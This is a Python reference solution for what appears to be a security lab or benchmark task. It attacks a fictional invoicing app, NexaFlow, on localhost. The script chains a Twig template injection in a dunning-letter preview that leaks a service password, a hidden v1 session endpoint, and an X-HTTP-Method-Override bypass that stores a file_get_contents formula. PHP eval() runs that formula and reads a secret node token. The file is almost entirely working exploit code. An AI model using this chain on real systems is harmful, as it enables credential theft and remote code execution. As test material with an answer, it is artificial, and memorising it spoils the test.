#!/usr/bin/env python3
"""REST-INS-03 Ledger columns: a dunning letter to a stored formula. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
  1. page   Invoices -> Dunning letters previews a letter in Twig's sandbox; the policy allows every getter of
            the tenant's classes, including the ledger connection's getPassword():
            {{ tenant.settings.ledger_service.password }}                                            (context)
  2. REST   POST /api/v1/service-sessions (only the v1 OpenAPI document lists it) opens a session for the
            ledger service account svc-ledger                                                        (feature)
  3. REST   POST /api/v1/ledger/columns with X-HTTP-Method-Override: PUT stores a shared computed column;
            the formula is stored as written                                                          (feature)
  4. REST   GET /api/v2/ledger/views/custom evaluates every stored column with PHP eval() for each row,
            so the stored formula reads the node token                                  (expression, second order)
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 1, and at step 3 when the service password is already known).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

TOKEN_FILE = "/srv/worker/secrets/node-token"
ACCOUNT = "svc-ledger"
LEGIT_COLUMN = {"name": "monthly_interest", "label": "Monthly interest", "formula": "round({balance} * 0.08 / 12, 2)"}
AUDIT_COLUMN = {"name": "audit", "label": "Audit", "formula": f"file_get_contents('{TOKEN_FILE}')"}


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        return json.loads(self.text) if self.text else None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.app = app.rstrip("/")
        self.browser = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.browser.open(self.app + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict, csrf_from: str | None = None) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(csrf_from or path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.browser.open(self.app + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def api(self, method: str, path: str, body=None, headers: dict | None = None,
            content_type: str = "application/json", key: bool = True) -> Response:
        hdrs = {**({"X-API-Key": self.key} if key else {}), **(headers or {})}
        data = None
        if body is not None:
            data = body.encode() if isinstance(body, str) else json.dumps(body).encode()
            hdrs["Content-Type"] = content_type
        req = urllib.request.Request(self.app + path, data=data, method=method, headers=hdrs)
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def letter(nf: NexaFlow, template: str) -> str:
    """Invoices -> Dunning letters -> Preview letter: the rendered letter (the srcdoc of the preview frame)."""
    status, page = nf.post_form("/invoices/dunning-letters/preview", {"letter_template": template, "invoice": ""},
                                csrf_from="/invoices/dunning-letters")
    frame = re.search(r'<iframe class="doc-frame[^"]*"[^>]*\ssrcdoc="([^"]*)"', page)
    if not frame:
        error = re.search(r'<div class="alert alert-error"[^>]*>(.*?)</div>', page, re.S)
        raise Blocked(f"step 1: the letter preview failed ({status}: {html.unescape(error.group(1)) if error else ''})")
    return html.unescape(frame.group(1))


def step1_service_password(nf: NexaFlow) -> str:
    print(f"[1] {letter(nf, 'Ledger: {{ tenant.settings.ledger_service.status }} as '
                        '{{ tenant.settings.ledger_service.account }}')!r}")
    password = letter(nf, "{{ tenant.settings.ledger_service.password }}").strip()
    if not re.fullmatch(r"[0-9a-f]{20}", password):
        raise Blocked(f"step 1: the letter does not reach the ledger service password ({password!r})")
    print(f"    {{{{ tenant.settings.ledger_service.password }}}} -> {password}")
    return password


def step2_session(nf: NexaFlow, password: str) -> str:
    v1 = nf.api("GET", "/api/v1/openapi.json", key=False).json()
    print(f"[2] v1 OpenAPI: {', '.join(p for p in v1['paths'] if 'ledger' in p or 'session' in p)}")
    r = nf.api("POST", "/api/v1/service-sessions", {"account": ACCOUNT, "password": password}, key=False)
    if r.status != 201:
        raise Blocked(f"step 2: no service session ({r.status}: {r.text[:200]})")
    print(f"    POST /api/v1/service-sessions -> {r.json()}")
    return r.json()["session"]


def put_column(nf: NexaFlow, session: str, column: dict) -> Response:
    return nf.api("POST", "/api/v1/ledger/columns", column, key=False,
                  headers={"X-HTTP-Method-Override": "PUT", "X-Service-Session": session})


def step3_store_columns(nf: NexaFlow, session: str) -> None:
    direct = nf.api("PUT", "/api/v1/ledger/columns", LEGIT_COLUMN, key=False, headers={"X-Service-Session": session})
    print(f"[3] PUT sent as PUT: {direct.status} {direct.text.strip()[:120]}")
    for column in (LEGIT_COLUMN, AUDIT_COLUMN):
        r = put_column(nf, session, column)
        if r.status != 200:
            raise Blocked(f"step 3: column {column['name']} was not saved ({r.status}: {r.text[:200]})")
        print(f"    POST + X-HTTP-Method-Override: PUT {column['name']} = {column['formula']} -> {r.json()['status']}")


def step4_node_token(nf: NexaFlow) -> str:
    r = nf.api("GET", "/api/v2/ledger/views/custom?limit=3")
    rows = (r.json() or {}).get("rows") if r.status == 200 else None
    value = str(rows[0].get("audit", "")) if rows else ""
    if not re.fullmatch(r"\s*[0-9a-f]{32}\s*", value):
        raise Blocked(f"step 4: the custom view did not read the file ({r.status}: {r.text[:200]})")
    print(f"[4] GET /api/v2/ledger/views/custom: columns {[c['name'] for c in r.json()['columns']]}; "
          f"{rows[0]['invoice_number']} monthly_interest={rows[0].get('monthly_interest')} audit={value.strip()}")
    return value.strip()


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user} (finance); API key {nf.key[:8]}…")
    password = step1_service_password(nf)
    session = step2_session(nf, password)
    step3_store_columns(nf, session)
    return step4_node_token(nf)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="marcus.lindqvist")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: node token of api-ins-ledger: {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
